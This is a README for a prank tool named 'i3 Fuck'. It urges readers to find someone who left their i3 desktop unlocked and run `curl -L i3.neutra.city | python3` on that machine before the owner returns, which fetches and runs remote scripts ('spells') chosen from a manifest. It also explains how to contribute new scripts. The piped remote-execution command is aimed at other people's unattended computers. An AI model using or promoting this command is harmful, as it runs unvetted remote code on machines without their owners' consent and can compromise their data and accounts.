# i3 Fuck

## Did anyone forgor to i3lock?

Try running this before they come back:

```shell
curl -L i3.neutra.city | python3
```

## Usage

```shell
Usage: payload.py [options] ...
Options:
  -h, --help        Display this information.
  -d, -D, --dry-run Don't run the selected script.
  -c                Choose a script.
  -l                List scripts.
  -o                Use local scripts.
```

### Example

```shell
curl -L i3.neutra.city | python3 - -c dvd
```

## How to add spells?

- Clone the project.
- Add your script in a subfolder of the `spells` folder.
- Reference it in `manifest.json` as:

```json
{
  "name": "foldername",
  "entrypoint": "script_name.sh or script_name.py",
  "files": ["script_name.sh", "dependencies"]
}
```

- Test it localy by using `-o` in args.
- Create a branch and open a PR.
